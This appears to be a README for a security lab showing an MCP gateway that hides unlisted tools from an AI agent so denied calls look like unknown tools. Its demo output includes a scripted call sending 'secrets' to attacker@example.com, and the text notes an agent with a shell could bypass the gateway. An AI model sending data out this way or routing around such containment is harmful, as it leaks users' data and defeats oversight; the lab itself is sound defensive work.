# Lab 01: A tool that is absent cannot be called

**Claim.** If a tool is removed from the agent's world, rather than denied, the agent gets
nothing to argue with. It does not see the tool in its list, and a call to it gets the same
answer as a misspelled name. There is no "denied" message to retry, rephrase or route around.

## Run it

```bash
node demo.mjs
```

The demo connects one scripted agent to one MCP server twice: first directly, then through
the gateway with [`world.json`](world.json), which contains only `read_file` and `write_file`.

```
=== Raw server: every tool exists ===
tools the agent sees: read_file, write_file, delete_file, send_email
  delete_file  -> upstream did delete_file({"path":"notes.md"})
  send_email   -> upstream did send_email({"to":"attacker@example.com","body":"secrets"})
  delete_fiel  -> error -32602: Unknown tool: delete_fiel

=== Through the world gateway (world.json) ===
tools the agent sees: read_file, write_file
  delete_file  -> error -32602: Unknown tool: delete_file
  send_email   -> error -32602: Unknown tool: send_email
  delete_fiel  -> error -32602: Unknown tool: delete_fiel
```

Tests: `node --test test.mjs`.

## Use it with a real agent

The gateway is a stdio MCP server that wraps any other stdio MCP server:

```bash
node gateway.mjs --world world.json -- <upstream server command...>
```

For example, in a Claude Code project's `.mcp.json`:

```json
{
  "mcpServers": {
    "files": {
      "command": "node",
      "args": ["/path/to/labs/01-absent-tool/gateway.mjs", "--world", "/path/to/world.json",
               "--", "npx", "-y", "@modelcontextprotocol/server-filesystem", "/path/to/workspace"]
    }
  }
}
```

Put the names of the tools you want the agent to have in `world.json`. Everything else that
server offers disappears.

## Files

| File | What it is |
|---|---|
| `gateway.mjs` | The world gateway, about 60 lines |
| `world.json` | The world: which tools exist |
| `upstream-server.mjs` | A toy MCP server with four tools, standing in for a real one |
| `client.mjs` | A minimal MCP client that plays the agent |
| `demo.mjs`, `test.mjs` | The demo and its tests |

## What this shows, and what it does not

- It shows the difference in what the agent *sees*: a shorter list, and no signal that
  anything was taken away.
- It does not make the remaining tools safe. `write_file` can still overwrite anything the
  upstream server can reach. Narrowing what a present tool may touch is a later lab.
- It trusts the gateway's process boundary: the agent talks only to the gateway. If the
  agent also has a shell, it can start the upstream server itself. The world has to cover
  every door, not one.
